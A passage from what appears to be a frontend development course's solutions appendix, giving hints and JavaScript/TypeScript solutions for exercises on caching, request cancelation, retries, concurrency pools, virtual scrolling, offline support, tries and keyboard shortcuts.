    if (!last && !leading) last = now;             // without leading, the first call starts the window
    lastArgs = args; lastThis = this;
    const remaining = wait - (now - last);
    if (remaining <= 0 || remaining > wait) {      // "> wait" guards against the system clock moving back
      clearTimeout(timer); timer = null;
      invoke();
    } else if (!timer && trailing) {
      timer = setTimeout(() => {
        timer = null;
        if (lastArgs) invoke();
        if (!leading) last = 0;                     // next burst starts a fresh window
      }, remaining);
    }
  }
  throttled.cancel = () => { clearTimeout(timer); timer = null; last = 0; lastArgs = lastThis = null; };
  return throttled;
}
```

### S3. Memoization and LRU caches

1. **Hint:** naive `fib(40)` makes over 300 million calls and takes seconds; memoized, it makes 41. Memoize the *recursive* function itself (`const fib = memoize(n => n < 2 ? n : fib(n - 1) + fib(n - 2))`), otherwise only the outer call is cached.
2. **Solution:** a map for O(1) lookup plus a doubly linked list for O(1) recency updates. Sentinel head and tail nodes remove all the edge cases.

```js
class LinkedLRU {
  #max; #map = new Map();
  #head = { prev: null, next: null };   // most recent side
  #tail = { prev: null, next: null };   // least recent side
  constructor(max) { this.#max = max; this.#head.next = this.#tail; this.#tail.prev = this.#head; }

  #unlink(node) { node.prev.next = node.next; node.next.prev = node.prev; }
  #pushFront(node) {
    node.next = this.#head.next; node.prev = this.#head;
    this.#head.next.prev = node; this.#head.next = node;
  }

  get(key) {
    const node = this.#map.get(key);
    if (!node) return undefined;
    this.#unlink(node); this.#pushFront(node);
    return node.value;
  }

  set(key, value) {
    let node = this.#map.get(key);
    if (node) { node.value = value; this.#unlink(node); }
    else { node = { key, value }; this.#map.set(key, node); }
    this.#pushFront(node);
    if (this.#map.size > this.#max) {
      const lru = this.#tail.prev;
      this.#unlink(lru);
      this.#map.delete(lru.key);
    }
  }
  get size() { return this.#map.size; }
}
```

3. **Hint:** call `memoizeAsync(fakeFetch)` twice in the same tick with the same key and count calls to `fakeFetch`: `Promise.all([get('a'), get('a')])` must call it once. Then make it reject and check that a third call after the failure tries again.

### S4. Race conditions and request cancelation

1. **Hint:** `const fakeApi = q => new Promise(r => setTimeout(() => r(\`results for ${q}\`), 100 + Math.random() * 900))`. Render whatever arrives, type fast, and watch the screen disagree with the input.
2. **Hint:** in the Network panel, aborted `fetch` requests show the status "(canceled)". With request IDs only, every request still completes; that's the visible difference between the two fixes.
3. **Solution:**

```js
let controller = null;
async function search(query) {
  controller?.abort();
  controller = new AbortController();
  const signal = AbortSignal.any([controller.signal, AbortSignal.timeout(5000)]);
  try {
    const res = await fetch(`/api/search?q=${encodeURIComponent(query)}`, { signal });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    render(await res.json());
  } catch (err) {
    if (err.name === 'AbortError') return;                    // superseded: ignore silently
    if (err.name === 'TimeoutError') return showError('Search is taking too long. Try again.');
    showError('Search failed.');
  }
}
```

### S5. Data caching, deduplication and stale-while-revalidate

1. **Hint:** search "react", "vue", "react" within 30 seconds: the third search should produce no network request. Make sure the cache key is the full URL including the query.
2. **Hint:** call `fetchWithCache(url)` three times synchronously and log `inFlight.size` after each call: it stays at 1. In the Network panel you'll see one request.
3. **Solution:** the `QueryCache` and `useQuery` hook in the React version of this topic are the solution. Test SWR by setting `maxAge` to 5 seconds, navigating away and back after 10: the old data must appear instantly, followed by a single background request.

### S6. Retry, backoff, timeouts and rate limits

1. **Hint:** `const flaky = () => Math.random() < 0.7 ? Promise.reject(new TypeError('network')) : Promise.resolve('ok')`. Log `attempt` and the chosen delay inside `retry` to see backoff and jitter.
2. **Solution:** prefer the server's delay when present, capped:

```js
async function retryWithRetryAfter(fn, { retries = 3, baseDelay = 300, maxDelay = 5000, maxRetryAfter = 60_000, shouldRetry = () => true, signal } = {}) {
  for (let attempt = 0; ; attempt++) {
    try {
      return await fn(attempt);
    } catch (err) {
      if (attempt >= retries || !shouldRetry(err) || signal?.aborted) throw err;
      const delay = err.retryAfterMs != null
        ? Math.min(err.retryAfterMs, maxRetryAfter)                       // the server knows best
        : Math.random() * Math.min(maxDelay, baseDelay * 2 ** attempt);   // full jitter
      await sleep(delay, { signal });                                     // the abortable sleep from topic 4
    }
  }
}
```

3. **Hint:** pass an `onRetry(delay, attempt)` callback into `retry` and drive a countdown with `setInterval` every second; "Retry now" aborts the current `sleep` through an `AbortController` and calls the function again immediately.

### S7. Limiting concurrency (promise pool)

1. **Hint:** keep a `running` counter: increment when a task starts, decrement in `finally`, and record the maximum. Assert `max <= limit`.
2. and 3. **Solution:** settle-style results, progress and cancelation together:

```js
async function promisePoolSettled(tasks, limit, { onProgress, signal } = {}) {
  const results = new Array(tasks.length);
  let next = 0, done = 0;

  async function worker() {
    while (next < tasks.length && !signal?.aborted) {   // stop taking new work after abort
      const index = next++;
      try {
        results[index] = { status: 'fulfilled', value: await tasks[index]({ signal }) };
      } catch (reason) {
        results[index] = { status: 'rejected', reason };
      }
      onProgress?.(++done, tasks.length);
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, tasks.length) }, worker));
  return results;
}
```

### S8. Event emitter (pub/sub)

1. **Solution:** store wildcard handlers under `'*'` and call them with the event name:

```js
emit(event, ...args) {
  for (const handler of [...(this.#handlers.get(event) ?? [])]) handler(...args);
  if (event !== '*') {
    for (const handler of [...(this.#handlers.get('*') ?? [])]) handler(event, ...args);
  }
}
```

2. **Hint:** the `<Toaster>` subscribes in an effect (`useEffect(() => toast.on('show', add), [])`; the returned unsubscribe *is* the cleanup), keeps an array of toasts in state, and removes each after a timeout. Render them in a live region (`role="status"`) so they're announced.
3. **Solution:**

```ts
type Events = {
  'cart:add': { id: string; name: string; price: number };
  'cart:clear': undefined;
};

class TypedEmitter<E extends Record<string, unknown>> {
  #handlers = new Map<keyof E, Set<(payload: never) => void>>();

  on<K extends keyof E>(event: K, handler: (payload: E[K]) => void): () => void {
    let set = this.#handlers.get(event);
    if (!set) { set = new Set(); this.#handlers.set(event, set); }
    set.add(handler as (payload: never) => void);
    return () => { set.delete(handler as (payload: never) => void); };
  }

  emit<K extends keyof E>(event: K, ...[payload]: E[K] extends undefined ? [] : [E[K]]): void {
    for (const handler of [...(this.#handlers.get(event) ?? [])]) (handler as (p: E[K]) => void)(payload as E[K]);
  }
}

const bus = new TypedEmitter<Events>();
bus.on('cart:add', item => console.log(item.price));   // item is typed
bus.emit('cart:add', { id: '1', name: 'Mouse', price: 25 });
bus.emit('cart:clear');                                 // no payload allowed
// bus.emit('cart:add', { id: 1 });                     // ❌ type error
```

### S9. Loading, empty and error states

1. **Hint:** idle, first load, success, empty, error, refreshing and partial. Most components are missing "refreshing" (they flash a spinner over good data) and "partial".
2. **Hint:** with 100 ms the spinner never appears; with 400 ms it appears at 300 ms and stays until 800 ms (the 500 ms minimum); with 2 s it appears at 300 ms and hides at 2 s. Use fake timers to test all three in milliseconds ([topic 30](#30-testing-frontend-patterns)).
3. **Hint:** wrap each widget in its own error boundary and Suspense boundary. For Retry, reset the boundary *and* clear the failed query, or the same rejected promise is thrown again.

### S10. Forms at scale: validation and async checks

1. **Hint:** track a `touched` set; validate on `focusout` the first time, on `input` afterwards. Screen readers should announce "invalid entry" plus the message when you focus a field: that comes from `aria-invalid` and `aria-describedby`.
2. **Hint:** use `createAsyncValidator` with a fake `check` that has random latency. Type "anna", "annabel", "anna" fast: the last answer must be for "anna", and the second "anna" should come from the cache with no request.
3. **Solution sketch:**

```js
function showErrorSummary(form, invalidFields) {
  const summary = form.querySelector('#error-summary');   // <div id="error-summary" hidden></div> at the top
  const heading = document.createElement('h2');
  heading.textContent = invalidFields.length === 1
    ? 'There is 1 problem with this form'
    : `There are ${invalidFields.length} problems with this form`;

  const list = document.createElement('ul');
  for (const field of invalidFields) {
    const link = document.createElement('a');
    link.href = `#${field.id}`;
    link.textContent = field.validationMessage;
    link.addEventListener('click', (e) => { e.preventDefault(); field.focus(); });
    const item = document.createElement('li');
    item.append(link);
    list.append(item);
  }

  summary.replaceChildren(heading, list);
  summary.hidden = false;
  summary.tabIndex = -1;       // focusable by script, not by Tab
  summary.focus();             // screen readers read the summary
}
```

### S11. Virtual scrolling (windowing)

1. **Hint:** in the Performance panel, compare the "Rendering" and "Painting" time and the DOM node count (Performance monitor). 50,000 rows typically means hundreds of milliseconds of layout and tens of thousands of nodes; virtualized, a few milliseconds and ~30 rows.
2. **Hint:** throttle the CPU to 6× and fling the scrollbar. Gaps appear when rendering can't keep up; an overscan of 3–10 rows usually suffices for fixed-height rows.
3. **Hint:** keep `heights[]` (measured or estimated) and rebuild `offsets[]` (prefix sums) when a height changes; use `findStartIndex` for the first row and walk forward until `offsets[i] > scrollTop + clientHeight`. The total height is `offsets.at(-1) + heights.at(-1)`.
4. **Hint:** fixed height: `container.scrollTop = index * itemHeight`. Variable height: `offsets[index]`, but rows that haven't been measured have estimated offsets, so after scrolling, re-measure and correct once more.

### S12. Infinite scroll

1. **Hint:** with "Slow 3G" and the `loading` flag removed, scroll quickly and watch the Network panel: you'll see duplicate page requests. Put the flag back and they disappear.
2. **Hint:** the fixed `loadMore` in this topic already shows a Retry button on error. Simulate failure by making `fetchPage` reject every third call.
3. **Hint:** save `{ pages, cursor, scrollY }` in `history.state` (or in a cache keyed by URL) before navigating away; on `popstate`, render the saved pages first and *then* restore `scrollY` ([topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration)).
4. **Solution:**

```tsx
import { useCallback, useEffect, useRef } from 'react';

export function useInfiniteScroll(onLoadMore: () => void, { rootMargin = '400px', enabled = true } = {}) {
  const callbackRef = useRef(onLoadMore);
  useEffect(() => { callbackRef.current = onLoadMore; });   // always call the latest callback

  // Callback ref: attach the observer to whatever element is the sentinel right now
  return useCallback((node: Element | null) => {
    if (!node || !enabled) return;
    const observer = new IntersectionObserver(
      entries => { if (entries[0].isIntersecting) callbackRef.current(); },
      { rootMargin },
    );
    observer.observe(node);
    return () => observer.disconnect();          // React 19: callback refs can return a cleanup
  }, [rootMargin, enabled]);
}

// usage:
// const sentinelRef = useInfiniteScroll(loadNextPage, { enabled: hasMore && !isLoading });
// return <>{items.map(renderItem)}<div ref={sentinelRef} style={{ height: 1 }} /></>;
```

Passing `enabled: !isLoading` re-creates the observer after each page loads, which also solves the "sentinel still visible, observer never fires again" problem: a new observer fires an initial callback.

### S13. Pagination: offset vs cursor

1. **Solution:**

```js
let posts = Array.from({ length: 50 }, (_, i) => ({ id: `p${50 - i}` }));   // newest first
const pageByOffset = (offset, limit) => posts.slice(offset, offset + limit);

const page1 = pageByOffset(0, 20);
posts = [{ id: 'p51' }, ...posts];                  // someone publishes a new post
const page2 = pageByOffset(20, 20);
console.log(page2[0].id === page1.at(-1).id);       // → true: a duplicate
```

2. **Solution:**

```js
function pageAfter(afterId, limit) {
  const start = afterId ? posts.findIndex(p => p.id === afterId) + 1 : 0;
  const items = posts.slice(start, start + limit);
  return { items, nextCursor: items.length === limit ? items.at(-1).id : null };
}
```

Inserting at the front no longer shifts what comes "after" `p31`. (A real server finds the cursor's position with an index, not `findIndex`.)

3. **Hint:** read the page with `Number(new URLSearchParams(location.search).get('page')) || 1`, clamp it to `1…totalPages`, and use `createUrlState` from [topic 14](#14-url-as-state-deep-links-filters-and-scroll-restoration).

### S14. URL as state: deep links, filters and scroll restoration

1. **Hint:** if anything differs after refresh, some state is still in memory. Search your code for `useState`/variables that hold filters and derive them from the URL instead.
2. **Hint:** after typing "shoes" and choosing two sorts, Back should go: second sort → first sort → the state before typing. If Back steps through letters, you used `pushState` for typing.
3. **Hint:** store `scrollY` and the loaded pages per history entry. On `popstate`, render from the stored pages synchronously (no fetch), then call `scrollTo`. If you must fetch, restore only after the content renders, and check `history.state` still matches the entry you're restoring (the user may have navigated again).

### S15. Lazy loading and code splitting

1. **Hint:** typical findings: a date library with all locales, a charting library in the main chunk, an icon set imported wholesale, two versions of the same package. [Topic 23](#23-bundle-size-tree-shaking-and-performance-budgets) has fixes for each.
2. **Hint:** in the Network panel, filter by JS and clear the log before clicking: the new chunk should appear only after the interaction (or the hover, once you add preloading).
3. **Hint:** measure with `performance.now()` from `pointerdown` to the first render of the lazy component, with "Slow 4G" throttling. Hover preloading usually saves most of the chunk download time.

### S16. The rendering pipeline and layout thrashing

1. **Hint:** the bad loop shows one purple "Layout" block per iteration, each with a red triangle ("Forced reflow"); the fixed version shows one. Click the warning: the summary links to the exact line that read `offsetWidth`.
2. **Hint:** buttons with `box-shadow` or `filter` transitions often repaint a large area. A transition on `transform` or `opacity` should flash only the button itself, or nothing.
3. **Hint:** the `left` trace shows Layout and Paint every frame; the `transform` trace shows mostly "Composite Layers". With CPU throttling, the `left` version visibly drops frames.

### S17. Observers: Intersection, Resize and Mutation

1. **Hint:** in the before-trace, look for many short scroll-handler tasks with `getBoundingClientRect` causing layout. After switching to `IntersectionObserver`, those tasks disappear; callbacks run only when visibility crosses a threshold.
2. **Hint:** `trackImpressions` in this topic is the solution. Test the edge cases: scroll an element in and out in under a second (no report), leave it visible for 2 seconds (one report), scroll back to it (no second report, because it was unobserved).
3. **Solution sketch:**

```js
function autoGrow(textarea) {
  const resize = () => { textarea.style.height = 'auto'; textarea.style.height = `${textarea.scrollHeight}px`; };
  textarea.addEventListener('input', resize);
  new ResizeObserver(resize).observe(textarea);   // width changes re-wrap the text, so height must follow
  resize();
}
```

The CSS-only version is `textarea { field-sizing: content; }`. It's a good example of the "can the platform do it?" question. Support is recent (Chrome 123, Safari 26.2 in December 2025, Firefox 152 in June 2026), so many users' browsers don't have it yet; keep the JavaScript version as a fallback behind `CSS.supports('field-sizing', 'content')` ([topic 41](#41-feature-detection-polyfills-and-progressive-enhancement)).

### S18. Keeping the main thread free: chunking and Web Workers

1. **Hint:** generate rows with `Array.from({ length: 500_000 }, (_, i) => ({ id: i, name: \`Item ${i}\` }))`. Send the rows to the worker **once** at startup and then send only queries; otherwise you pay the structured-clone cost on every keystroke. Cancel stale filters by tagging each message with a request ID and ignoring old replies ([topic 4](#4-race-conditions-and-request-cancelation)).
2. **Hint:** without chunking you'll see one long task of hundreds of milliseconds; with `processInChunks`, a series of ~50 ms tasks with gaps where input and painting can happen. The total time is slightly longer; the page is responsive throughout.
3. **Solution sketch** (worker side):

```js
// csv-worker.js
self.onmessage = async ({ data: file }) => {
  const reader = file.stream().pipeThrough(new TextDecoderStream()).getReader();
  let buffer = '', rows = 0, bytes = 0;
  for (;;) {
    const { value, done } = await reader.read();
    if (done) break;
    bytes += value.length;                            // characters, close enough for a progress bar
    buffer += value;
    const lines = buffer.split('\n');
    buffer = lines.pop();                             // keep the partial last line for the next chunk
    rows += lines.length;
    self.postMessage({ type: 'progress', ratio: Math.min(1, bytes / file.size) });
  }
  if (buffer) rows++;
  self.postMessage({ type: 'done', rows });
};
```

`File` objects can be posted to workers cheaply, and streaming means a 1 GB file never has to fit in memory at once. Real CSV parsing must also handle quoted fields containing newlines; use a library such as Papa Parse for that.

### S19. CSS performance

1. **Hint:** same as the pipeline exercise: Layout every frame with `left`, compositor-only with `transform`. Also check that the panel stays smooth with 6× CPU throttling.
2. **Hint:** compare "Rendering" time in the first Performance trace after load, with and without `content-visibility: auto`. Check that `contain-intrinsic-size: auto 800px` keeps the scrollbar from jumping as you scroll.
3. **Hint:** the Layers panel (More tools → Layers) shows each compositor layer and the reason it was created ("has a will-change: transform", "has an active animation"). Count them before and after adding `will-change` to a list of cards.

### S20. Core Web Vitals: measuring what users feel

1. **Hint:** field data (top of the report, from the Chrome UX Report) is real users over 28 days at the 75th percentile; lab data (the Lighthouse section) is one simulated load. Differences usually come from devices, networks and user interactions that lab tests don't reproduce. Some sites have no field data because they have too little traffic.
2. **Hint:** INP and CLS are reported when the page is hidden or unloaded, so switch tabs to see the final values. Use `onINP(log, { reportAllChanges: true })` while debugging to see each update.
3. **Hint:** an `<img>` without `width`/`height` above a paragraph, loading over "Slow 4G", produces a visible shift. The Performance panel's "Layout shifts" track highlights the shifted region; adding dimensions (or `aspect-ratio`) brings CLS to zero for that element.

### S21. Loading performance: resource hints, images and HTTP caching

1. **Hint:** fingerprinted assets usually show "(memory cache)" or "(disk cache)" on the second load with no request at all; HTML and API responses often show `304 Not Modified` if they have `ETag`s, or a full `200` if they aren't cacheable.
2. **Hint:** use Squoosh (squoosh.app) or the `sharp` npm package. Typical results for a photo: AVIF noticeably smaller than WebP, WebP smaller than JPEG at similar visual quality. Compare visually at 100% zoom, not just by size.
3. **Hint:** with "Disable cache" on, widen the window and watch the Network panel: the browser requests a larger candidate when the layout width times the device pixel ratio needs it. It doesn't download a smaller one when you shrink the window if it already has a larger one.

### S22. Prefetching on intent and perceived speed

1. **Hint:** clear the Network log, hover a link and wait: the chunk request should start about 65 ms after hovering, and clicking should show the chunk served from memory with no new request. Move the mouse quickly across a menu: nothing should be prefetched.
2. **Hint:** measure from `pointerdown` to the moment the product name renders (`performance.mark` in both places). With data prefetching on hover, much of the API latency disappears from that measurement.
3. **Hint:** Chrome DevTools → Application → Background services → Speculative loads lists rules, candidates and whether each prefetch was used. Test in a Chromium browser, which has the most complete support and this DevTools panel.

### S23. Bundle size: tree shaking and performance budgets

1. **Hint:** sort the treemap by gzip size. Candidates for removal: a library replaced by a platform API (`moment` → `Intl`/`Temporal`, `axios` → `fetch`, `lodash` → native methods), unused UI kits, duplicated versions.
2. **Hint:** run the budget script in CI after the build step. Prove it works by adding a large dependency in a branch: the pipeline must fail with a readable message.
3. **Hint:** after switching `import _ from 'lodash'` to `import { debounce } from 'lodash-es'`, the lodash box in the treemap should shrink from the whole library to a few small modules.

### S24. Memory leaks: finding and fixing them

1. **Hint:** after opening and closing the leaky widget 10 times, the Comparison view shows growth in closures (`(closure)`) and the Performance monitor shows the event listener count stepping up by one each time. After the fix, both return to baseline.
2. **Hint:** filter for "Detached" in the snapshot; expand a `Detached HTMLDivElement` and read the Retainers panel. The chain ends at your module-level array (shown by its variable name). Removing the reference makes the entry disappear from the next snapshot.
3. **Hint:** for each effect, ask: "If this component unmounts right now, does anything it started keep running?" Common misses: `setInterval`, `window` listeners, WebSocket/SSE connections, third-party widget instances, and observers.

### S25. Real-time data: polling, SSE and WebSockets

1. **Hint:** in the Network panel, switch to another tab for 30 seconds and come back: there should be no requests while hidden, and one immediately on return.
2. **Solution** (Node, no dependencies):

```js
// sse-server.mjs: run with `node sse-server.mjs`, then open http://localhost:3000
import { createServer } from 'node:http';

createServer((req, res) => {
  if (req.url === '/time') {
    res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache', Connection: 'keep-alive' });
    let id = 0;
    const timer = setInterval(() => res.write(`id: ${++id}\ndata: ${JSON.stringify({ now: new Date().toISOString() })}\n\n`), 1000);
    req.on('close', () => clearInterval(timer));   // the client went away: stop writing
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/html' });
  res.end(`<p id="t">…</p><script>
    new EventSource('/time').onmessage = e => { document.getElementById('t').textContent = JSON.parse(e.data).now; };
  </script>`);
}).listen(3000);
```

3. **Hint:** stop the server and watch the client's `onclose` schedule reconnects with growing, jittered delays; restart it and check that `attempt` resets on `onopen`. Add a message queue: `send()` while disconnected pushes into an array that is flushed on `onopen`.

### S26. Optimistic updates

1. **Hint:** give each new todo a temporary ID (`crypto.randomUUID()`) and a `pending: true` flag; on success, replace it with the server's version; on failure, remove it (for adds), restore it (for deletes), or flip it back (for toggles), and show a message.
2. **Hint:** model each message as `{ id, text, status: 'sending' | 'sent' | 'failed' }`. "Retry" re-sends with the **same** client ID so the server can deduplicate if the first attempt actually arrived.
3. **Solution:** send the desired final state, and only let the latest response win:

```js
const latest = new Map();   // postId → request number

async function setLiked(post, liked) {
  const requestNo = (latest.get(post.id) ?? 0) + 1;
  latest.set(post.id, requestNo);
  const previous = { liked: post.liked, likes: post.likes };
  post.likes += liked === post.liked ? 0 : liked ? 1 : -1;
  post.liked = liked;
  render(post);
  try {
    const res = await fetch(`/api/posts/${post.id}/like`, { method: liked ? 'PUT' : 'DELETE' });   // idempotent
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
  } catch {
    if (latest.get(post.id) !== requestNo) return;   // a newer click already changed the state: don't roll back over it
    Object.assign(post, previous);
    render(post);
    showToast("Couldn't update like.");
  }
}
```

### S27. Browser storage and cross-tab sync

1. **Hint:** fill storage with `try { for (let i = 0; ; i++) localStorage.setItem('fill' + i, 'x'.repeat(100_000)); } catch (e) { console.log(e.name); }` and confirm `createStore().set()` returns `false` instead of throwing. Then write `localStorage.setItem('myapp:v1:theme', '{bad json')` and confirm `get` returns the fallback. Clean up afterwards.
2. **Hint:** in `onupgradeneeded`, check `oldVersion`: if it's `1`, open a cursor over `notes` (the upgrade transaction is available as `request.transaction`) and add `tags: []` to each record.
3. **Hint:** `navigator.locks.request('poller', () => new Promise(() => startPolling()))` holds the lock forever in one tab; when that tab closes, the lock is released and the next waiting tab's callback runs, so polling moves automatically.

### S28. Offline support: service workers and IndexedDB

1. **Hint:** load the site once online (so the service worker installs and caches the app shell), then check "Offline" in the Network panel and reload. Application → Service workers shows the worker's state; "Update on reload" helps during development.
2. **Hint:** keep a `queue` object store of pending changes `{ id, op, payload, createdAt }`. On `online` (and on app start), send them in order; delete each only after the server confirms. Use client-generated IDs so retries are idempotent.
3. **Solution sketch:**

```js
// main.js
const registration = await navigator.serviceWorker.register('/sw.js');
registration.addEventListener('updatefound', () => {
  const worker = registration.installing;
  worker?.addEventListener('statechange', () => {
    if (worker.state === 'installed' && navigator.serviceWorker.controller) {
      showBanner('A new version is available.', 'Reload', () => worker.postMessage('SKIP_WAITING'));
    }
  });
});
let reloading = false;
navigator.serviceWorker.addEventListener('controllerchange', () => {
  if (!reloading) { reloading = true; location.reload(); }
});

// sw.js
self.addEventListener('message', (event) => { if (event.data === 'SKIP_WAITING') self.skipWaiting(); });
```

### S29. Accessibility for interactive components

1. **Hint:** for the hand-built modal: save `document.activeElement`, set `inert` on the rest of the page, move focus to the first focusable element, handle `Escape`, and restore focus on close. A focus trap without `inert` must also handle `Tab` and `Shift+Tab` wrapping manually. Compare how many lines that took with `showModal()`.
2. **Hint:** follow the APG Tabs pattern exactly: `role="tablist"`, `role="tab"` with `aria-selected` and `aria-controls`, `role="tabpanel"` with `aria-labelledby`, roving tabindex on the tabs, and arrow keys to move. Decide between automatic activation (selecting on focus) and manual activation (Enter/Space).
3. **Hint:** keep a list as you go: unreachable controls, invisible focus, focus lost after deleting or closing something, and custom widgets that ignore Enter and Space. Fix the focus-visibility issues first; they affect everyone else on the list.

### S30. Testing frontend patterns

1. **Hint:** break the implementation in three ways and check a test fails each time: remove `clearTimeout`, forget to clear `lastArgs` in `invoke`, and call `fn` with the first arguments instead of the last.
2. **Hint:** the race test in this topic is the solution. A minimal `createSearch` that passes it:

```js
export function createSearch({ fetchFn, render }) {
  let controller = null;
  return async function search(query) {
    controller?.abort();
    controller = new AbortController();
    try {
      const res = await fetchFn(`/api/search?q=${encodeURIComponent(query)}`, { signal: controller.signal });
      render(await res.json());
    } catch (err) {
      if (err.name !== 'AbortError') throw err;
    }
  };
}
```

3. **Hint:** for the modal test, query only by role and name: `getByRole('button', { name: 'Delete account' })`, `getByRole('dialog', { name: 'Delete your account?' })`. If a query fails, the accessible name is probably missing, which is a real bug.

### S31. Observability: error tracking, RUM and source maps

1. **Hint:** an error thrown in a click handler reaches `window.onerror`; a rejected promise without `catch` reaches `unhandledrejection`; an error inside `setTimeout` reaches `window.onerror`. Check the breadcrumbs show the click that preceded each.
2. **Hint:** with the `source-map` package: `await SourceMapConsumer.with(rawMap, null, c => c.originalPositionFor({ line, column }))` returns the original file, line and name for a minified position from the stack trace.
3. **Solution:**

```js
function percentile(values, p) {
  const sorted = [...values].sort((a, b) => a - b);
  const index = Math.ceil((p / 100) * sorted.length) - 1;   // nearest-rank method
  return sorted[Math.max(0, Math.min(sorted.length - 1, index))];
}
const samples = [120, 95, 180, 2400, 130, 110, 160, 140, 3100, 105];
percentile(samples, 50);   // → 130
percentile(samples, 75);   // → 180
percentile(samples, 95);   // → 3100: the slow tail an average would hide
```

### S32. State machines

1. **Hint:** list every combination your booleans allow, mark the impossible ones, and notice which bugs they explain. The reducer replaces three `useState` calls with one `useReducer`, and the JSX becomes a `switch` on `state.status`.
2. **Solution:**

```js
const uploadMachine = {
  initial: 'idle',
  states: {
    idle:      { on: { START: 'uploading' } },
    uploading: { on: { PAUSE: 'paused', PROGRESS: 'uploading', DONE: 'success', FAIL: 'error', CANCEL: 'idle' } },
    paused:    { on: { RESUME: 'uploading', CANCEL: 'idle' } },
    success:   { on: { RESET: 'idle' } },
    error:     { on: { RETRY: 'uploading', CANCEL: 'idle' } },
  },
};

function transition(machine, state, event) {
  return machine.states[state].on[event] ?? state;
}

let s = uploadMachine.initial;
for (const e of ['START', 'PAUSE', 'DONE', 'RESUME', 'DONE']) s = transition(uploadMachine, s, e);
console.log(s);   // → 'success' (the DONE while paused was ignored: impossible transitions can't happen)
```

3. **Hint:** draw boxes for states and arrows labelled with events. Every arrow you can't name is a missing event; every box without an exit is a place users get stuck.

### S33. Undo and redo

1. **Hint:** handle both `Ctrl` and `Cmd` (`event.ctrlKey || event.metaKey`), `z` for undo and `Shift+Z` (and often `Ctrl+Y` on Windows) for redo. Don't intercept them while focus is in a native text field, which has its own undo ([topic 38](#38-keyboard-shortcuts-and-command-palettes)).
2. **Solution:** commit to history only after a pause, while showing every keystroke immediately:

```js
function createTypingHistory(history, { wait = 500 } = {}) {
  let pending = null;
  let timer;
  return {
    type(text) {
      pending = text;                            // the screen shows `pending` right away
      clearTimeout(timer);
      timer = setTimeout(() => { history.set({ text: pending }); pending = null; }, wait);
    },
    flush() { clearTimeout(timer); if (pending !== null) { history.set({ text: pending }); pending = null; } },
  };
}
// Call flush() before undo(), so the last burst of typing becomes its own undo step.
```

3. **Hint:** remove the item from the UI immediately, start a 5-second timer that sends the `DELETE`, and cancel the timer if "Undo" is clicked. Send the request on `pagehide` too (with `fetch(..., { keepalive: true })`), or the delete is lost when the tab closes.

### S34. Drag and drop with pointer events

1. **Hint:** on `pointerdown`, measure the parent and card rects once; in `pointermove`, clamp `offsetX` to `[parent.left - cardStart.left, parent.right - cardStart.right]` (and the same for Y).
2. **Hint:** each item gets "Move up" and "Move down" buttons; after moving, keep focus on the same button of the moved item (it's now at a new index), and announce "Item moved to position 2 of 5" in a live region.
3. **Hint:** store the board as data (`{ todo: [...ids], done: [...ids] }`); during a drag, find the column under the pointer with `document.elementFromPoint(x, y)?.closest('[data-column]')` (the dragged card needs `pointer-events: none` while dragging so it isn't the element found). On drop, update the data and re-render.

### S35. Animating layout changes: FLIP and the View Transitions API

1. **Hint:** `flip()` handles moves. For additions, animate `opacity` and `transform: scale(0.95)` in after insertion; for removals, animate out first, then remove the element in the animation's `finished` promise.
2. **Hint:** give the selected thumbnail and the large image the same `view-transition-name` only during the transition (set it right before `startViewTransition`, remove it afterwards), because names must be unique on the page.
3. **Hint:** check `matchMedia('(prefers-reduced-motion: reduce)').matches` in both code paths, and in CSS wrap `::view-transition-*` animations in a `@media (prefers-reduced-motion: no-preference)` block.

### S36. File uploads: progress and chunking

1. **Hint:** the drop zone needs `dragover` with `event.preventDefault()` (otherwise the browser opens the file), and `drop` reads `event.dataTransfer.files`. Reuse `validate()`, `URL.createObjectURL` for previews, and `uploadFile` with an `AbortController` per file.
2. **Hint:** `promisePoolSettled` from the promise pool solution, with one task per file: `() => uploadFile(file, url, { onProgress: p => updateRow(file, p), signal })`.
3. **Hint:** before uploading, ask the server `GET /api/uploads/:id` for the chunk indexes it already has, and skip those. Simulate the drop by aborting after 3 chunks; on resume, only the remaining chunks should be sent.

### S37. Trie: fast prefix search

1. **Hint:** generate words with random letters; build the trie once (outside the timing). Measure many searches with `performance.now()`. For short prefixes the trie wins by a large factor; for the first character it collects many results, so the `limit` matters.
2. **Solution:** store a count per word and collect all matches before sorting:

```js
class RankedTrie {
  #root = { children: new Map(), word: null, count: 0 };

  insert(word, count = 0) {
    let node = this.#root;
    for (const ch of word.toLowerCase()) {
      if (!node.children.has(ch)) node.children.set(ch, { children: new Map(), word: null, count: 0 });
      node = node.children.get(ch);
    }
    node.word = word;
    node.count = count;
  }

  choose(word) { this.insert(word, (this.#find(word.toLowerCase())?.count ?? 0) + 1); }   // the user picked it

  #find(prefix) {
    let node = this.#root;
    for (const ch of prefix) { node = node.children.get(ch); if (!node) return null; }
    return node;
  }

  search(prefix, limit = 10) {
    const start = this.#find(prefix.toLowerCase());
    if (!start) return [];
    const matches = [];
    const stack = [start];
    while (stack.length) {
      const node = stack.pop();
      if (node.word !== null) matches.push(node);
      stack.push(...node.children.values());
    }
    return matches.sort((a, b) => b.count - a.count || a.word.localeCompare(b.word))
                  .slice(0, limit).map(n => n.word);
  }
}
```

Collecting every match is fine for moderate data. For huge tries, store the top-k words at each node (updated on insert) so a search reads them directly.

3. **Hint:** the command palette in [topic 38](#38-keyboard-shortcuts-and-command-palettes) plus this trie: open on `mod+k`, filter with `search(query)`, and reuse the capstone's keyboard handling and live region.

### S38. Keyboard shortcuts and command palettes

1. **Hint:** call `pushScope()` when the modal opens and the returned function when it closes. Test three things: with the modal open, `j` does nothing (the page's scope is hidden) until you bind a `j` inside the modal's scope; `j` typed into an input in the page does nothing; and `mod+k` still works inside an input (because it has `allowInInputs`). Also press `Ctrl+K` on a Mac (or the Windows key + `K` elsewhere): it must not be treated as a plain `k`.
2. **Hint:** the palette is the capstone's combobox inside a `<dialog>`: `showModal()` on `mod+k`, filter with `filterCommands`, run the command on `Enter`, then close and return focus to where the user was.
3. **Hint:** map the canonical combo to display text: on macOS `mod` → `⌘`, `alt` → `⌥`, `shift` → `⇧`; elsewhere `Ctrl`, `Alt`, `Shift` joined with `+`. Render each key in a `<kbd>` element.

### S39. Request batching and API shape: REST vs GraphQL on the client

